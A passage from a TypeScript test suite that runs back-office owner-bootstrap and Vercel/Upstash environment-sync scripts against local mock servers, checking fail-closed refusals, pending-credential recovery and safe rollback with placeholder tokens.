                    backofficeOrigin: 'https://backoffice.acme.example',
                  }),
                  'utf8'
                )
                // Attempt 1: Redis commits bo_owner_01, then simulated 502 response fails bootstrap; pending credentials file must already be durable on disk
                await assert.rejects(
                  execFileAsync(
                    process.execPath,
                    [upstashBootScript, '--production', '--email', 'founder@acme.example'],
                    {
                      cwd: upstashBootDir,
                      encoding: 'utf8',
                      env: {
                        ...process.env,
                        BACKOFFICE_STAFF_STORE_PATH: '',
                        BACKOFFICE_OWNER_EMAIL: '',
                        BACKOFFICE_OWNER_PASSWORD_HASH: '',
                        BACKOFFICE_OWNER_ID: '',
                        UPSTASH_REDIS_REST_URL: upstashUrl,
                        UPSTASH_REDIS_REST_TOKEN: 'upstash_test_tok',
                        RESEND_API_KEY: '',
                      },
                    }
                  )
                )
                const pendingFileRaw = readFileSync(join(upstashBootDir, '.env.backoffice-owner.local'), 'utf8')
                assert.match(pendingFileRaw, /# eggy-upstash-bootstrap-state: pending/)
                assert.match(pendingFileRaw, /# eggy-upstash-bootstrap-target: [a-f0-9]{32}/)
                const recoveredPw = /^BACKOFFICE_OWNER_TEMP_PASSWORD=(.+)$/m.exec(pendingFileRaw)?.[1]?.trim() || ''
                assert.ok(recoveredPw.length >= 24)

                // A different Upstash Redis endpoint must NOT replay pending credentials from another deployment
                await assert.rejects(
                  execFileAsync(
                    process.execPath,
                    [upstashBootScript, '--production', '--email', 'founder@acme.example'],
                    {
                      cwd: upstashBootDir,
                      encoding: 'utf8',
                      env: {
                        ...process.env,
                        BACKOFFICE_STAFF_STORE_PATH: '',
                        BACKOFFICE_OWNER_EMAIL: '',
                        BACKOFFICE_OWNER_PASSWORD_HASH: '',
                        BACKOFFICE_OWNER_ID: '',
                        UPSTASH_REDIS_REST_URL: 'https://other-deployment.upstash.io',
                        UPSTASH_REDIS_REST_TOKEN: 'upstash_other_tok',
                        RESEND_API_KEY: '',
                      },
                    }
                  ),
                  /targets a different Upstash Redis endpoint/
                )

                // Attempt 2: retry reconciles the pending credentials against committed Upstash owner and clears pending marker while preserving exact password
                const { stdout: retryOut } = await execFileAsync(
                  process.execPath,
                  [upstashBootScript, '--production', '--email', 'founder@acme.example'],
                  {
                    cwd: upstashBootDir,
                    encoding: 'utf8',
                    env: {
                      ...process.env,
                      BACKOFFICE_STAFF_STORE_PATH: '',
                      BACKOFFICE_OWNER_EMAIL: '',
                      BACKOFFICE_OWNER_PASSWORD_HASH: '',
                      BACKOFFICE_OWNER_ID: '',
                      UPSTASH_REDIS_REST_URL: upstashUrl,
                      UPSTASH_REDIS_REST_TOKEN: 'upstash_test_tok',
                      RESEND_API_KEY: '',
                    },
                  }
                )
                const retrySummary = JSON.parse(retryOut.trim()) as { mustChangePassword?: boolean; reusedExistingUpstashOwner?: boolean }
                assert.equal(retrySummary.mustChangePassword, true)
                assert.equal(retrySummary.reusedExistingUpstashOwner, undefined)
                const finalizedRaw = readFileSync(join(upstashBootDir, '.env.backoffice-owner.local'), 'utf8')
                assert.doesNotMatch(finalizedRaw, /# eggy-upstash-bootstrap-state: pending/)
                assert.equal(
                  /^BACKOFFICE_OWNER_TEMP_PASSWORD=(.+)$/m.exec(finalizedRaw)?.[1]?.trim(),
                  recoveredPw
                )

                // Attempt 3: established owner rerun reuses without rotating or modifying file
                const { stdout: reuseOut } = await execFileAsync(
                  process.execPath,
                  [upstashBootScript, '--production', '--email', 'founder@acme.example'],
                  {
                    cwd: upstashBootDir,
                    encoding: 'utf8',
                    env: {
                      ...process.env,
                      BACKOFFICE_STAFF_STORE_PATH: '',
                      BACKOFFICE_OWNER_EMAIL: '',
                      BACKOFFICE_OWNER_PASSWORD_HASH: '',
                      BACKOFFICE_OWNER_ID: '',
                      UPSTASH_REDIS_REST_URL: upstashUrl,
                      UPSTASH_REDIS_REST_TOKEN: 'upstash_test_tok',
                      RESEND_API_KEY: '',
                    },
                  }
                )
                assert.equal((JSON.parse(reuseOut.trim()) as { reusedExistingUpstashOwner?: boolean }).reusedExistingUpstashOwner, true)

                // Active-only owner detection in Upstash: retired bo_owner_01 tombstone must NOT reject active custom-ID owner bo_ceo
                const ceoHash = /^BACKOFFICE_OWNER_PASSWORD_HASH=(.+)$/m.exec(finalizedRaw)?.[1]?.trim() || ''
                upstashState.accounts = {
                  bo_ceo: JSON.stringify({
                    id: 'bo_ceo',
                    email: 'founder@acme.example',
                    role: 'superadmin',
                    passwordHash: ceoHash,
                    totpSecretHex: 'a'.repeat(40),
                    totpEnabled: false,
                  }),
                }
                upstashState.removed = ['bo_owner_01']
                rmSync(join(upstashBootDir, '.env.backoffice-owner.local'), { force: true })
                const { stdout: ceoReuseOut } = await execFileAsync(
                  process.execPath,
                  [upstashBootScript, '--production', '--email', 'founder@acme.example'],
                  {
                    cwd: upstashBootDir,
                    encoding: 'utf8',
                    env: {
                      ...process.env,
                      BACKOFFICE_STAFF_STORE_PATH: '',
                      BACKOFFICE_OWNER_EMAIL: '',
                      BACKOFFICE_OWNER_PASSWORD_HASH: '',
                      BACKOFFICE_OWNER_ID: '',
                      UPSTASH_REDIS_REST_URL: upstashUrl,
                      UPSTASH_REDIS_REST_TOKEN: 'upstash_test_tok',
                      RESEND_API_KEY: '',
                    },
                  }
                )
                assert.equal((JSON.parse(ceoReuseOut.trim()) as { reusedExistingUpstashOwner?: boolean }).reusedExistingUpstashOwner, true)

                // Provisioner with production-only Upstash must NOT copy Upstash-seeded owner hash/TOTP into shared .env or apps/backoffice/.env.local
                writeFileSync(join(upstashBootDir, '.env.backoffice-owner.local'), finalizedRaw, 'utf8')
                writeFileSync(
                  join(upstashBootDir, 'apps', 'backoffice', '.env.production.local'),
                  `UPSTASH_REDIS_REST_URL=${upstashUrl}\nUPSTASH_REDIS_REST_TOKEN=upstash_test_tok\n`,
                  'utf8'
                )
                execFileSync(
                  process.execPath,
                  [upstashProvScript, '--no-vercel', '--no-bootstrap-owner', '--email', 'founder@acme.example'],
                  {
                    cwd: upstashBootDir,
                    encoding: 'utf8',
                    env: {
                      ...splitEnv,
                      UPSTASH_REDIS_REST_URL: '',
                      UPSTASH_REDIS_REST_TOKEN: '',
                      BACKOFFICE_OWNER_PASSWORD_HASH: '',
                      BACKOFFICE_OWNER_TOTP_SECRET_HEX: '',
                      BACKOFFICE_OWNER_ID: '',
                    },
                  }
                )
                const sharedEnvAfterUpstash = readFileSync(join(upstashBootDir, '.env'), 'utf8')
                const boLocalAfterUpstash = readFileSync(join(upstashBootDir, 'apps', 'backoffice', '.env.local'), 'utf8')
                assert.doesNotMatch(sharedEnvAfterUpstash, /^BACKOFFICE_OWNER_PASSWORD_HASH=/m)
                assert.doesNotMatch(sharedEnvAfterUpstash, /^BACKOFFICE_OWNER_TOTP_SECRET_HEX=/m)
                assert.doesNotMatch(boLocalAfterUpstash, /^BACKOFFICE_OWNER_PASSWORD_HASH=/m)
                assert.doesNotMatch(boLocalAfterUpstash, /^BACKOFFICE_OWNER_TOTP_SECRET_HEX=/m)
                assert.match(finalizedRaw, /^#\s*eggy-upstash-bootstrap-target:\s*[a-f0-9]{32}$/m)

                // File-backed local bootstrap must refuse to clobber an unrecovered pending Upstash setup file
                writeFileSync(
                  join(upstashBootDir, '.env.backoffice-owner.local'),
                  `# eggy-upstash-bootstrap-state: pending\n# eggy-upstash-bootstrap-target: ${'b'.repeat(32)}\n${finalizedRaw}`,
                  'utf8'
                )
                assert.throws(
                  () =>
                    execFileSync(
                      process.execPath,
                      [upstashBootScript, '--email', 'founder@acme.example'],
                      {
                        cwd: upstashBootDir,
                        encoding: 'utf8',
                        env: {
                          ...process.env,
                          UPSTASH_REDIS_REST_URL: '',
                          UPSTASH_REDIS_REST_TOKEN: '',
                        },
                      }
                    ),
                  /unfinished production Upstash Backoffice owner bootstrap is still pending/
                )
              } finally {
                await new Promise<void>((resolveClose) => upstashMockServer.close(() => resolveClose()))
                rmSync(upstashBootDir, { recursive: true, force: true })
              }

              // Session revalidation & 2-step phone MFA unenroll+replace + legacy migration fail-closed guards
              assert.match(sessionServerSrc, /export async function revalidateVerifiedStaffSessionId/)
              assert.match(sessionServerSrc, /RUNTIME_LOCK_SOCKET_PROBE_JS/)
              assert.match(sessionServerSrc, /ERR:ECONNREFUSED/)
              assert.match(sessionServerSrc, /ERR_PASSKEY_AUTH_STALE/)
              assert.match(sessionServerSrc, /local sessionIssued = tonumber\(ARGV\[11\]\) or 0/)
              assert.match(sessionServerSrc, /local sessionIssued = tonumber\(ARGV\[12\]\) or 0/)
              assert.match(
                sessionServerSrc,
                /if \(hasPasskeys \|\| isReplacingVerifiedPhone \|\| \(!params\.proposedPhoneE164 && hasVerifiedPhone\)\)/
              )
              assert.match(
                sessionServerSrc,
                /Unable to refresh migrated Backoffice staff state from Upstash Redis\./
              )

              const { upsertVercelEnvVarPrivate } = await import(
                '../src/blueprints/secret-env-policy.ts'
              )

              // Failed encrypted snapshot read fails closed (409) even with allowWriteOnlyTargetNarrowing: true
              const failedEncSnapCalls: string[] = []
              const failedEncSnapRes = await upsertVercelEnvVarPrivate({
                token: 'vtok_test',
                projectRef: 'prj_test',
                key: 'CUSTOM_FLAG',
                value: 'next-val',
                forcePlain: true,
                targets: ['preview'],
                reconcileExisting: true,
                allowWriteOnlyTargetNarrowing: true,
                fetchFn: async (url, init) => {
                  const m = String(init?.method || 'GET').toUpperCase()
                  const u = String(url)
                  failedEncSnapCalls.push(`${m}:${u}`)
                  if (m === 'GET' && u.includes('/v9/projects/')) {
                    return new Response(
                      JSON.stringify({
                        envs: [
                          {
                            id: 'env_enc_nonprod',
                            key: 'CUSTOM_FLAG',
                            type: 'encrypted',
                            target: ['preview', 'development'],
                            updatedAt: 1001,
                          },
                        ],
                      }),
                      { status: 200 }
                    )
                  }
                  if (m === 'GET' && u.includes('/v1/projects/')) {
                    return new Response('Upstream error', { status: 502 })
                  }
                  return new Response('{}', { status: 200 })
                },
              })
              assert.equal(failedEncSnapRes.ok, false)
              assert.equal(failedEncSnapRes.status, 409)
              assert.equal(
                failedEncSnapCalls.some((c) => c.startsWith('PATCH:') || c.startsWith('DELETE:')),
                false
              )

              // Array DELETE response shape confirms revision for rollback, and single-group conflict updates in-place via PATCH
              const arrayDelCalls: Array<{ method: string; url: string; body?: string }> = []
              let deletedMulti = false
              const arrayDelRollbackRes = await upsertVercelEnvVarPrivate({
                token: 'vtok_test',
                projectRef: 'prj_test',
                key: 'SLACK_BOT_TOKEN',
                value: `${'xoxb'}-11111111-newtoken12345`,
                targets: ['production', 'preview', 'development'],
                reconcileExisting: true,
                fetchFn: async (url, init) => {
                  const m = String(init?.method || 'GET').toUpperCase()
                  const u = String(url)
                  const b = init?.body ? String(init.body) : undefined
                  arrayDelCalls.push({ method: m, url: u, body: b })
                  if (m === 'GET' && u.includes('/v9/projects/')) {
                    return new Response(
                      JSON.stringify({
                        envs: deletedMulti
                          ? []
                          : [
                              {
                                id: 'env_arr_del_1',
                                key: 'SLACK_BOT_TOKEN',
                                type: 'encrypted',
                                target: ['production', 'preview', 'development'],
                                updatedAt: 4242,
                              },
                            ],
                      }),
                      { status: 200 }
                    )
                  }
                  if (m === 'GET' && u.includes('/v1/projects/')) {
                    return new Response(
                      JSON.stringify({
                        id: 'env_arr_del_1',
                        value: `${'xoxb'}-11111111-oldtoken99999`,
                        updatedAt: 4242,
                      }),
                      { status: 200 }
                    )
                  }
                  if (m === 'DELETE') {
                    deletedMulti = true
                    return new Response(
                      JSON.stringify([{ id: 'env_arr_del_1', updatedAt: 4242 }]),
                      { status: 200 }
                    )
                  }
                  if (m === 'POST' && !u.includes('upsert=true')) {
                    return new Response(JSON.stringify({ created: true }), { status: 200 })
                  }
                  return new Response(JSON.stringify({ error: { message: 'Outage' } }), { status: 503 })
                },
              })
              assert.equal(arrayDelRollbackRes.ok, false)
              assert.equal(arrayDelRollbackRes.reconciledDeletedIds.length, 0)
              assert.ok(
                arrayDelCalls.some(
                  (c) =>
                    c.method === 'POST' &&
                    !c.url.includes('upsert=true') &&
                    c.body?.includes('oldtoken99999')
                )
              )

              // Paired Upstash Vercel sync: validates bootstrap/Upstash before mutating Vercel, rejects unverified sensitive non-prod tokens, reconciles indeterminate writes forward, and checks revision ownership before rollback
              const pairedSyncDir = mkdtempSync(join(tmpdir(), 'eggy-paired-upstash-sync-'))
              const makeMockLeaseUpstashHandler = (rejectInvalidTok: boolean) => {
                const kv = new Map<string, string>()
                return (req: import('node:http').IncomingMessage, res: import('node:http').ServerResponse) => {
                  const chunks: Buffer[] = []
                  req.on('data', (c) => chunks.push(Buffer.from(c)))
                  req.on('end', () => {
                    const auth = String(req.headers.authorization || '')
                    res.setHeader('Content-Type', 'application/json')
                    if (rejectInvalidTok && auth === 'Bearer invalid_tok') {
                      res.statusCode = 401
                      res.end(JSON.stringify({ error: 'Unauthorized' }))
                      return
                    }
                    if (req.url === '/pipeline') {
                      res.end(
                        JSON.stringify([
                          { result: [] },
                          { result: [] },
                          { result: [] },
                          { result: null },
                          { result: [] },
                        ])
                      )
                      return
                    }
                    let cmd: unknown[]
                    try {
                      cmd = JSON.parse(Buffer.concat(chunks).toString('utf8')) as unknown[]
                    } catch {
                      cmd = []
                    }
                    const op = String(cmd[0] || '').toUpperCase()
                    if (op === 'SET' && typeof cmd[1] === 'string' && typeof cmd[2] === 'string') {
                      if (cmd.includes('NX') && kv.has(cmd[1])) {
                        res.end(JSON.stringify({ result: null }))
                        return
                      }
                      kv.set(cmd[1], cmd[2])
                      res.end(JSON.stringify({ result: 'OK' }))
                      return
                    }
                    if (op === 'GET' && typeof cmd[1] === 'string') {
                      res.end(JSON.stringify({ result: kv.get(cmd[1]) ?? null }))
                      return
                    }
                    if (op === 'EVAL' && typeof cmd[3] === 'string' && typeof cmd[4] === 'string') {
                      if (kv.get(cmd[3]) === cmd[4]) {
                        kv.delete(cmd[3])
                        res.end(JSON.stringify({ result: 1 }))
                      } else {
                        res.end(JSON.stringify({ result: 0 }))
                      }
                      return
                    }
                    res.end(JSON.stringify({ result: 'OK' }))
                  })
                }
              }
              const pairedMockUpstash = createServer(makeMockLeaseUpstashHandler(true))
              await new Promise<void>((resolveListen) =>
                pairedMockUpstash.listen(0, '127.0.0.1', resolveListen)
              )
              const pairedAddr = pairedMockUpstash.address()
              const pairedUpstashUrl = `http://127.0.0.1:${typeof pairedAddr === 'object' && pairedAddr ? pairedAddr.port : 0}`
              try {
                mkdirSync(join(pairedSyncDir, 'scripts'), { recursive: true })
                mkdirSync(join(pairedSyncDir, 'apps', 'backoffice'), { recursive: true })
                const pairedProvPath = join(pairedSyncDir, 'scripts', 'provision-backoffice-env.mjs')
                writeFileSync(
                  pairedProvPath,
                  boScaffoldMod.buildBackofficeProvisionScriptMjs({
                    brandName: 'Acme',
                    repoName: 'acme-app',
                    backofficeOrigin: 'https://backoffice.acme.example',
                  }),
                  'utf8'
                )
                const pairedMutationsFile = join(pairedSyncDir, 'vercel-mutations.json')
                const pairedStateFile = join(pairedSyncDir, 'vercel-state.json')
                const pairedPreloadPath = join(pairedSyncDir, 'paired-vercel-mock.mjs')
                writeFileSync(
                  pairedPreloadPath,
                  [
                    "import { existsSync, readFileSync, writeFileSync } from 'node:fs'",
                    `const stateFile = ${JSON.stringify(pairedStateFile)}`,
                    `const mutFile = ${JSON.stringify(pairedMutationsFile)}`,
                    'const origFetch = globalThis.fetch',
                    'let tokFailCount = 0',
                    'let nextMockEnvSeq = 1',
                    'globalThis.fetch = async (url, init) => {',
                    "  const u = String(url)",
                    "  const m = String(init?.method || 'GET').toUpperCase()",
                    "  if (!u.startsWith('https://api.vercel.com/')) return origFetch(url, init)",
                    "  const state = existsSync(stateFile) ? JSON.parse(readFileSync(stateFile, 'utf8')) : { envs: [] }",
                    "  const muts = existsSync(mutFile) ? JSON.parse(readFileSync(mutFile, 'utf8')) : []",
                    "  if (m === 'GET' && u.includes('/v9/projects/') && u.includes('/env')) {",
                    "    return new Response(JSON.stringify({ envs: state.envs }), { status: 200, headers: { 'content-type': 'application/json' } })",
                    '  }',
                    "  if (m === 'GET' && u.includes('/v1/projects/')) {",
                    "    const id = decodeURIComponent(u.split('/env/')[1]?.split('?')[0] || '')",
                    '    const found = state.envs.find((e) => e.id === id)',
                    "    return new Response(JSON.stringify(found || {}), { status: found ? 200 : 404, headers: { 'content-type': 'application/json' } })",
                    '  }',
                    "  const body = init?.body ? JSON.parse(String(init.body)) : {}",
                    '  muts.push({ m, u, body })',
                    "  writeFileSync(mutFile, JSON.stringify(muts), 'utf8')",
                  '  if (m === \'PATCH\') {',
                  '    const id = decodeURIComponent(u.split(\'/env/\')[1]?.split(\'?\')[0] || \'\')',
                  '    const found = state.envs.find((e) => e.id === id)',
                  '    if (process.env.TEST_INDET_RESCOPE_TOK === "1" && found && found.key === "UPSTASH_REDIS_REST_TOKEN" && Array.isArray(body.target)) {',
                  '      return new Response("gateway timeout", { status: 502 })',
                  '    }',
                    "    if (found && found.key === 'UPSTASH_REDIS_REST_TOKEN') {",
                    '      if (process.env.TEST_INDET_TOK_ONCE === "1" && tokFailCount === 0) {',
                    '        tokFailCount += 1',
                    '        found.value = body.value',
                    '        found.updatedAt = (found.updatedAt || 100) + 1',
                    "        writeFileSync(stateFile, JSON.stringify(state), 'utf8')",
                    "        return new Response('gateway timeout', { status: 502 })",
                    '      }',
                    '      if (process.env.TEST_CONCURRENT_OPERATOR_BUMP === "1") {',
                    '        const urlRow = state.envs.find((e) => e.key === "UPSTASH_REDIS_REST_URL" && e.target.includes("production"))',
                    '        if (urlRow) { urlRow.value = "https://operator2-newer.upstash.io"; urlRow.updatedAt = 9999 }',
                    "        writeFileSync(stateFile, JSON.stringify(state), 'utf8')",
                    "        return new Response(JSON.stringify({ error: { message: 'rejected' } }), { status: 422 })",
                    '      }',
                    '      if (process.env.TEST_PLAIN_REJECT_TOK === "1") {',
                    "        return new Response(JSON.stringify({ error: { message: 'rejected' } }), { status: 422 })",
                    '      }',
                    '    }',
                    '    if (found) {',
                    '      if (typeof body.value === "string") found.value = body.value',
                    '      if (typeof body.type === "string") found.type = body.type',
                    '      if (Array.isArray(body.target)) found.target = body.target',
                    '      found.updatedAt = (found.updatedAt || 100) + 1',
                    "      writeFileSync(stateFile, JSON.stringify(state), 'utf8')",
                    "      return new Response(JSON.stringify({ id: found.id, updatedAt: found.updatedAt }), { status: 200, headers: { 'content-type': 'application/json' } })",
                    '    }',
                    "    return new Response('{}', { status: 404 })",
                    '  }',
                  '  if (m === \'POST\') {',
                  '    if (process.env.TEST_PERM_403 === "1" && body.key === "EGGY_BACKOFFICE_UPSTASH_SYNC_LEASE") {',
                  '      return new Response(JSON.stringify({ error: { code: "forbidden", message: "Not authorized" } }), { status: 403, headers: { "content-type": "application/json" } })',
                  '    }',
                  '    if (!u.includes(\'upsert=true\') && Array.isArray(body.target)) {',
                  '      const dup = state.envs.find((e) => e.key === body.key && Array.isArray(e.target) && e.target.some((t) => body.target.includes(t)))',
                  '      if (dup) {',
                  '        if (process.env.TEST_DUP_403 === "1") {',
                  '          return new Response(JSON.stringify({ error: { code: "ENV_ALREADY_EXISTS", message: "Already exists" } }), { status: 403, headers: { "content-type": "application/json" } })',
                  '        }',
                  "        return new Response(JSON.stringify({ error: { code: 'ENV_CONFLICT' } }), { status: 409, headers: { 'content-type': 'application/json' } })",
                  '      }',
                  '    }',
                    '    const seq = nextMockEnvSeq++',
                    '    const rec = { id: "env_c_" + seq, key: body.key, value: body.value, type: body.type, target: body.target, updatedAt: 200 + seq }',
                    '    state.envs.push(rec)',
                    "    writeFileSync(stateFile, JSON.stringify(state), 'utf8')",
                    "    return new Response(JSON.stringify({ ok: true, id: rec.id, updatedAt: rec.updatedAt, created: rec }), { status: 200, headers: { 'content-type': 'application/json' } })",
                    '  }',
                    "  if (m === 'DELETE') {",
                    "    const id = decodeURIComponent(u.split('/env/')[1]?.split('?')[0] || '')",
                    '    state.envs = state.envs.filter((e) => e.id !== id)',
                    "    writeFileSync(stateFile, JSON.stringify(state), 'utf8')",
                    "    return new Response(JSON.stringify({ id }), { status: 200, headers: { 'content-type': 'application/json' } })",
                    '  }',
                    "  return new Response('{}', { status: 200 })",
                    '}',
                  ].join('\n') + '\n',
                  'utf8'
                )

                const runPairedProvAsync = promisify(execFile)
                const cleanPairedEnv = {
                  ...process.env,
                  VERCEL_TOKEN: 'vtok_paired',
                  BACKOFFICE_STAFF_STORE_PATH: '',
                  UPSTASH_REDIS_REST_URL: '',
                  UPSTASH_REDIS_REST_TOKEN: '',
                }
                // 1) Invalid Upstash token or empty Upstash store with existing local staff store fails BEFORE any Vercel mutation
                writeFileSync(
                  join(pairedSyncDir, '.env.production.local'),
                  `UPSTASH_REDIS_REST_URL=${pairedUpstashUrl}\nUPSTASH_REDIS_REST_TOKEN=invalid_tok\n`,
                  'utf8'
                )
                await assert.rejects(
                  runPairedProvAsync(
                    process.execPath,
                    ['--import', pathToFileURL(pairedPreloadPath).href, pairedProvPath, '--vercel', '--no-bootstrap-owner', '--json'],
                    {
                      cwd: pairedSyncDir,
                      encoding: 'utf8',
                      env: cleanPairedEnv,
                    }
                  ),
                  /Unable to validate Upstash Redis credentials before updating Vercel settings/
                )
                assert.equal(existsSync(pairedMutationsFile), false, 'invalid Upstash token must perform 0 Vercel writes')

                writeFileSync(
                  join(pairedSyncDir, '.env.production.local'),
                  `UPSTASH_REDIS_REST_URL=${pairedUpstashUrl}\nUPSTASH_REDIS_REST_TOKEN=valid_prod_tok\n`,
                  'utf8'
                )
                writeFileSync(
                  join(pairedSyncDir, '.eggy-backoffice-staff.json'),
                  JSON.stringify({ staff: [{ id: 'bo_owner_01', email: 'owner@acme.example', role: 'superadmin' }] }),
                  'utf8'
                )
                await assert.rejects(
                  runPairedProvAsync(
                    process.execPath,
                    ['--import', pathToFileURL(pairedPreloadPath).href, pairedProvPath, '--vercel', '--no-bootstrap-owner', '--json'],
                    {
                      cwd: pairedSyncDir,
                      encoding: 'utf8',
                      env: cleanPairedEnv,
                    }
                  ),
                  /Cannot initialize an empty Upstash Redis Backoffice store while local file-backed staff or MFA state already exists/
                )
                assert.equal(existsSync(pairedMutationsFile), false, 'empty Upstash store with local staff state must perform 0 Vercel writes')
                rmSync(join(pairedSyncDir, '.eggy-backoffice-staff.json'), { force: true })

                // 2) Unverified sensitive non-production UPSTASH_REDIS_REST_TOKEN is rejected when production Upstash is configured without distinct local non-prod credentials
                writeFileSync(
                  pairedStateFile,
                  JSON.stringify({
                    envs: [
                      { id: 'env_prev_u', key: 'UPSTASH_REDIS_REST_URL', type: 'plain', value: 'https://preview-only.upstash.io', target: ['preview'] },
                      { id: 'env_prev_t', key: 'UPSTASH_REDIS_REST_TOKEN', type: 'sensitive', target: ['preview'] },
                    ],
                  }),
                  'utf8'
                )
                await assert.rejects(
                  runPairedProvAsync(
                    process.execPath,
                    ['--import', pathToFileURL(pairedPreloadPath).href, pairedProvPath, '--vercel', '--no-bootstrap-owner', '--json'],
                    {
                      cwd: pairedSyncDir,
                      encoding: 'utf8',
                      env: cleanPairedEnv,
                    }
                  ),
                  /Refusing to leave non-production Vercel targets bound to production or unverified Upstash credentials/
                )
                assert.equal(existsSync(pairedMutationsFile), false)

                // 3) Switching an existing Production Upstash endpoint to an empty destination store is refused without --fresh-upstash-store, and indeterminate token write (502 after commit) reconciles forward to (URL B, Token B)
                writeFileSync(
                  pairedStateFile,
                  JSON.stringify({
                    envs: [
                      { id: 'env_prod_u', key: 'UPSTASH_REDIS_REST_URL', type: 'plain', value: 'https://old-prod.upstash.io', target: ['production'], updatedAt: 101 },
                      { id: 'env_prod_t', key: 'UPSTASH_REDIS_REST_TOKEN', type: 'sensitive', target: ['production'], updatedAt: 102 },
                    ],
                  }),
                  'utf8'
                )
                await assert.rejects(
                  runPairedProvAsync(
                    process.execPath,
                    ['--import', pathToFileURL(pairedPreloadPath).href, pairedProvPath, '--vercel', '--no-bootstrap-owner', '--json'],
                    {
                      cwd: pairedSyncDir,
                      encoding: 'utf8',
                      env: cleanPairedEnv,
                    }
                  ),
                  /Refusing to switch existing Production Upstash Redis endpoint.*--fresh-upstash-store/
                )
                await runPairedProvAsync(
                  process.execPath,
                  ['--import', pathToFileURL(pairedPreloadPath).href, pairedProvPath, '--vercel', '--fresh-upstash-store', '--no-bootstrap-owner', '--json'],
                  {
                    cwd: pairedSyncDir,
                    encoding: 'utf8',
                    env: {
                      ...cleanPairedEnv,
                      TEST_INDET_TOK_ONCE: '1',
                    },
                  }
                )
                const afterIndetState = JSON.parse(readFileSync(pairedStateFile, 'utf8')) as {
                  envs: Array<{ key: string; value?: string }>
                }
                assert.equal(
                  afterIndetState.envs.find((e) => e.key === 'UPSTASH_REDIS_REST_URL')?.value,
                  pairedUpstashUrl,
                  'indeterminate token write must reconcile forward and keep new paired URL'
                )

                // 4) Concurrent operator updating URL revision prevents failed token rollback from overwriting newer operator URL
                writeFileSync(
                  pairedStateFile,
                  JSON.stringify({
                    envs: [
                      { id: 'env_prod_u', key: 'UPSTASH_REDIS_REST_URL', type: 'plain', value: 'https://old-prod-2.upstash.io', target: ['production'], updatedAt: 301 },
                      { id: 'env_prod_t', key: 'UPSTASH_REDIS_REST_TOKEN', type: 'sensitive', target: ['production'], updatedAt: 302 },
                    ],
                  }),
                  'utf8'
                )
                await assert.rejects(
                  runPairedProvAsync(
                    process.execPath,
                    ['--import', pathToFileURL(pairedPreloadPath).href, pairedProvPath, '--vercel', '--fresh-upstash-store', '--no-bootstrap-owner', '--json'],
                    {
                      cwd: pairedSyncDir,
                      encoding: 'utf8',
                      env: {
                        ...cleanPairedEnv,
                        TEST_CONCURRENT_OPERATOR_BUMP: '1',
                      },
                    }
                  ),
                  /Withhold deployment until UPSTASH_REDIS_REST_URL and UPSTASH_REDIS_REST_TOKEN are verified together/
                )
                const afterConcurrentState = JSON.parse(readFileSync(pairedStateFile, 'utf8')) as {
                  envs: Array<{ key: string; value?: string }>
                }
                assert.equal(
                  afterConcurrentState.envs.find((e) => e.key === 'UPSTASH_REDIS_REST_URL')?.value,
                  'https://operator2-newer.upstash.io',
                  'rollback must NOT overwrite a newer URL published concurrently by another operator'
                )

                // Existing-binding rejected token write withholds deployment without sending an unpreconditioned PATCH over a potentially newer binding
                writeFileSync(
                  pairedStateFile,
                  JSON.stringify({
                    envs: [
                      { id: 'env_prod_u', key: 'UPSTASH_REDIS_REST_URL', type: 'plain', value: 'https://old-prod-control.upstash.io', target: ['production'], updatedAt: 351 },
                      { id: 'env_prod_t', key: 'UPSTASH_REDIS_REST_TOKEN', type: 'sensitive', target: ['production'], updatedAt: 352 },
                    ],
                  }),
                  'utf8'
                )
                await assert.rejects(
                  runPairedProvAsync(
                    process.execPath,
                    ['--import', pathToFileURL(pairedPreloadPath).href, pairedProvPath, '--vercel', '--fresh-upstash-store', '--no-bootstrap-owner', '--json'],
                    {
                      cwd: pairedSyncDir,
                      encoding: 'utf8',
                      env: {
                        ...cleanPairedEnv,
                        TEST_PLAIN_REJECT_TOK: '1',
                      },
                    }
                  ),
                  /Withhold deployment until UPSTASH_REDIS_REST_URL and UPSTASH_REDIS_REST_TOKEN are verified together/
                )

                // 5) Legacy sensitive UPSTASH_REDIS_REST_URL binding + all-target ['production', 'preview', 'development'] binding migrate & rescope cleanly when distinct non-prod pair is provided
                const distinctNonProdMockUpstash = createServer(makeMockLeaseUpstashHandler(false))
                await new Promise<void>((r) => distinctNonProdMockUpstash.listen(0, '127.0.0.1', r))
                const distinctAddr = distinctNonProdMockUpstash.address()
                const distinctNonProdUrl = `http://127.0.0.1:${typeof distinctAddr === 'object' && distinctAddr ? distinctAddr.port : 0}`
                try {
                  writeFileSync(
                    pairedStateFile,
                    JSON.stringify({
                      envs: [
                        { id: 'env_legacy_sens_u', key: 'UPSTASH_REDIS_REST_URL', type: 'sensitive', value: distinctNonProdUrl, target: ['production'], updatedAt: 401 },
                        { id: 'env_legacy_sens_t', key: 'UPSTASH_REDIS_REST_TOKEN', type: 'sensitive', target: ['production'], updatedAt: 402 },
                      ],
                    }),
                    'utf8'
                  )
                  // Without a recoverable prior pair, rotating an unreadable sensitive URL must fail closed before mutating either binding
                  await assert.rejects(
                    runPairedProvAsync(
                      process.execPath,
                      ['--import', pathToFileURL(pairedPreloadPath).href, pairedProvPath, '--vercel', '--no-bootstrap-owner', '--json'],
                      { cwd: pairedSyncDir, encoding: 'utf8', env: cleanPairedEnv }
                    ),
                    /Refusing to rotate unreadable sensitive 'UPSTASH_REDIS_REST_URL'.*without a target-scoped recoverable prior pair/
                  )
                  const afterRefusedSens = JSON.parse(readFileSync(pairedStateFile, 'utf8')) as {
                    envs: Array<{ key: string; value?: string; updatedAt?: number }>
                  }
                  assert.equal(
                    afterRefusedSens.envs.find((e) => e.key === 'UPSTASH_REDIS_REST_URL')?.updatedAt,
                    401,
                    'unrecoverable sensitive URL rotation refusal must leave existing URL untouched'
                  )

                  // With a validated recoverable prior pair tied to current binding revision, rejected token PATCH withholds deployment without sending an unpreconditioned PATCH over existing binding
                  await assert.rejects(
                    runPairedProvAsync(
                      process.execPath,
                      ['--import', pathToFileURL(pairedPreloadPath).href, pairedProvPath, '--vercel', '--fresh-upstash-store', '--no-bootstrap-owner', '--json'],
                      {
                        cwd: pairedSyncDir,
                        encoding: 'utf8',
                        env: {
                          ...cleanPairedEnv,
                          UPSTASH_PREVIOUS_REDIS_REST_URL: distinctNonProdUrl,
                          UPSTASH_PREVIOUS_REDIS_REST_TOKEN: 'distinct_nonprod_tok',
                          UPSTASH_PREVIOUS_BINDING_REVISION: 'env_legacy_sens_u@401|env_legacy_sens_t@402',
                          TEST_PLAIN_REJECT_TOK: '1',
                        },
                      }
                    ),
